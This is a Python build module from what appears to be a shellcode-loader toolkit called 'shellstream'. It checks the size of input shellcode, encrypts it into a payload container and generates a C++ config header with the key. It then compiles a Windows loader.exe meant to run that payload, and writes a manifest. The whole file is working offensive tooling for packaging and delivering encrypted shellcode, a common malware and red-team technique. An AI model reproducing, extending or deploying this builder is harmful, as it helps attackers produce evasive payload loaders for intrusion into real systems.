"""Build pipeline: encrypt shellcode, generate config, compile the loader."""

from __future__ import annotations

import hashlib
import json
import os
import shutil
import tempfile
from dataclasses import dataclass
from datetime import datetime, timezone
from pathlib import Path
from typing import Any, Callable, Optional

from . import __version__
from .codegen import generate_config_header
from .compiler import CompilerError, compile_with, find_compiler
from .crypto import pack_payload
from .model import BuildConfig, ConfigError, MAX_SHELLCODE_BYTES


class BuildError(RuntimeError):
    """Raised when the build pipeline fails."""


@dataclass
class BuildResult:
    output_dir: Path
    files: dict[str, Path]
    config: BuildConfig
    shellcode_size: int
    payload_size: int
    manifest: dict[str, Any]
    logs: list[str]
    compiler: Optional[str] = None


def find_loader_dir() -> Path:
    candidates: list[Path] = []
    env_dir = os.environ.get("SHELLSTREAM_LOADER_DIR")
    if env_dir:
        candidates.append(Path(env_dir))
    # Repo layout: <root>/builder/shellstream/builder.py -> <root>/loader
    candidates.append(Path(__file__).resolve().parents[2] / "loader")
    candidates.append(Path.cwd() / "loader")
    for candidate in candidates:
        if (candidate / "src" / "main.cpp").is_file():
            return candidate.resolve()
    raise BuildError(
        "Loader sources not found. Run from the repository root, install the "
        "builder in editable mode, or set SHELLSTREAM_LOADER_DIR."
    )


def build_loader(
    shellcode: bytes,
    config: BuildConfig,
    output_dir: str | Path,
    *,
    compiler_preference: str = "auto",
    no_compile: bool = False,
    log_callback: Optional[Callable[[str], None]] = None,
) -> BuildResult:
    logs: list[str] = []

    def log(message: str) -> None:
        logs.append(message)
        if log_callback is not None:
            log_callback(message)

    shellcode = bytes(shellcode)
    if not shellcode:
        raise BuildError("shellcode is empty")
    if len(shellcode) > MAX_SHELLCODE_BYTES:
        raise BuildError(
            f"shellcode is {len(shellcode)} bytes, limit is {MAX_SHELLCODE_BYTES}"
        )

    auto_key = config.key is None and config.encryption != "none"
    try:
        resolved = config.resolved()
    except ConfigError as exc:
        raise BuildError(str(exc)) from exc

    log(
        f"[*] Shellcode: {len(shellcode)} bytes, encryption: {resolved.encryption}"
        + (" (auto-generated key)" if auto_key else "")
    )
    payload = pack_payload(shellcode, resolved.encryption, resolved.key or b"")
    log(f"[*] SSP1 payload container: {len(payload)} bytes")

    output_path = Path(output_dir)
    try:
        output_path.mkdir(parents=True, exist_ok=True)
    except OSError as exc:
        raise BuildError(f"cannot create output directory {output_path}: {exc}") from exc

    generated_header = generate_config_header(resolved)

    with tempfile.TemporaryDirectory(prefix="shellstream-build-") as temp_name:
        temp_dir = Path(temp_name)
        generated_dir = temp_dir / "generated"
        generated_dir.mkdir()
        header_path = generated_dir / "config_generated.h"
        header_path.write_text(generated_header, encoding="utf-8")

        staged_payload = temp_dir / "payload.bin"
        staged_payload.write_bytes(payload)

        staged_exe: Optional[Path] = None
        compiler_description: Optional[str] = None

        if no_compile:
            log("[!] --no-compile: skipping loader compilation")
        else:
            try:
                loader_dir = find_loader_dir()
                compiler = find_compiler(compiler_preference)
            except (BuildError, CompilerError) as exc:
                raise BuildError(str(exc)) from exc
            compiler_description = compiler.describe()
            log(f"[*] Compiler: {compiler_description}")
            log(f"[*] Loader sources: {loader_dir}")
            candidate_exe = temp_dir / "loader.exe"
            try:
                compile_with(
                    compiler,
                    loader_dir,
                    generated_dir,
                    candidate_exe,
                    debug=resolved.debug,
                    log=log,
                )
            except CompilerError as exc:
                raise BuildError(str(exc)) from exc
            staged_exe = candidate_exe

        files: dict[str, Path] = {}
        if staged_exe is not None:
            loader_target = output_path / "loader.exe"
            shutil.copy2(staged_exe, loader_target)
            files["loader.exe"] = loader_target

        payload_target = output_path / "payload.bin"
        shutil.copy2(staged_payload, payload_target)
        files["payload.bin"] = payload_target

        if no_compile:
            generated_target_dir = output_path / "generated"
            generated_target_dir.mkdir(parents=True, exist_ok=True)
            generated_target = generated_target_dir / "config_generated.h"
            shutil.copy2(header_path, generated_target)
            files["generated/config_generated.h"] = generated_target

        manifest: dict[str, Any] = {
            "version": __version__,
            "created_utc": datetime.now(timezone.utc).isoformat(timespec="seconds"),
            "shellcode_size": len(shellcode),
            "payload_size": len(payload),
            "payload_sha256": hashlib.sha256(payload).hexdigest(),
            "loader_sha256": (
                hashlib.sha256(staged_exe.read_bytes()).hexdigest()
                if staged_exe is not None
                else None
            ),
            "config": resolved.public_dict(),
            "files": [],
        }

        manifest_target = output_path / "build.json"
        files["build.json"] = manifest_target
        manifest["files"] = list(files.keys())
        manifest_target.write_text(
            json.dumps(manifest, indent=2) + "\n", encoding="utf-8"
        )

        for name, path in files.items():
            log(f"[+] {path} ({path.stat().st_size} bytes)")
        if no_compile:
            log(
                "[!] generated/config_generated.h contains the encryption key; "
                "do not serve that directory"
            )
        log("[+] Build complete")

    return BuildResult(
        output_dir=output_path,
        files=files,
        config=resolved,
        shellcode_size=len(shellcode),
        payload_size=len(payload),
        manifest=manifest,
        logs=logs,
        compiler=compiler_description,
    )
